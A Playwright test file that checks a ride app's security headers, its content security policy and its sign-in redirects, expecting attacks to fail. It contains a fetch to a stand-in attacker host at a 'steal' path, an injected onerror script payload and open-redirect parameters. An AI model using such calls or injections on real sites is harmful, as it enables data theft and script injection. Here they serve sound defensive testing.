import { test, expect } from '@playwright/test';
import { sample, signIn, useBackend } from './support/ridemate';

test('the security policy blocks foreign scripts, pictures and connections, and lets Razorpay load', async ({ page }) => {
  await page.addInitScript(() => { window.blocked = []; document.addEventListener('securitypolicyviolation', (e) => window.blocked.push(`${e.effectiveDirective} ${e.blockedURI}`)); });
  await page.route('https://checkout.razorpay.com/**', (r) => r.fulfill({ contentType: 'text/javascript', body: 'window.Razorpay = function () {}; const s = document.createElement("style"); s.textContent = "i{}"; document.head.append(s);' }));
  await page.route('https://evil.example/**', (r) => r.fulfill({ contentType: 'text/javascript', body: 'window.evil = 1' }));
  await useBackend(page, sample());
  const answer = await page.goto('/ridemate');
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
  expect(answer.headers()).toMatchObject({ 'x-frame-options': 'DENY', 'x-content-type-options': 'nosniff', 'referrer-policy': 'strict-origin-when-cross-origin' });
  // The finished page holds no script of its own (the policy allows none), and our program takes it over.
  expect(await page.locator('script:not([src]):not([type="application/ld+json"])').count()).toBe(0);
  await page.waitForFunction(() => Object.keys(document.querySelector('main h1')).some((k) => k.startsWith('__reactFiber')));
  expect(await page.evaluate(() => window.blocked)).toEqual([]);
  const tried = await page.evaluate(async () => {
    const load = (src) => new Promise((done) => { const s = document.createElement('script'); s.src = src; s.onload = () => done(true); s.onerror = () => done(false); document.head.append(s); });
    const razorpay = await load('https://checkout.razorpay.com/v1/checkout.js');
    const evil = await load('https://evil.example/x.js');
    const inline = document.createElement('script'); inline.textContent = 'window.inline = 1'; document.head.append(inline);
    const holder = document.createElement('div'); holder.innerHTML = '<img src="/nothing.png" onerror="window.attribute = 1">'; document.body.append(holder);
    const sent = await fetch('https://evil.example/steal', { mode: 'no-cors' }).then(() => true, () => false);
    await new Promise((done) => { setTimeout(done, 300); });
    return { razorpay, checkout: typeof window.Razorpay, evil, ran: [window.evil, window.inline, window.attribute], sent };
  });
  expect(tried).toEqual({ razorpay: true, checkout: 'function', evil: false, ran: [undefined, undefined, undefined], sent: false });
});

test('nobody is sent to a foreign page after signing in', async ({ page }) => {
  await useBackend(page, sample());
  await signIn(page);
  await page.goto('/login?next=https://evil.example&redirect=//evil.example');
  await expect(page).toHaveURL(/\/customer/);
});
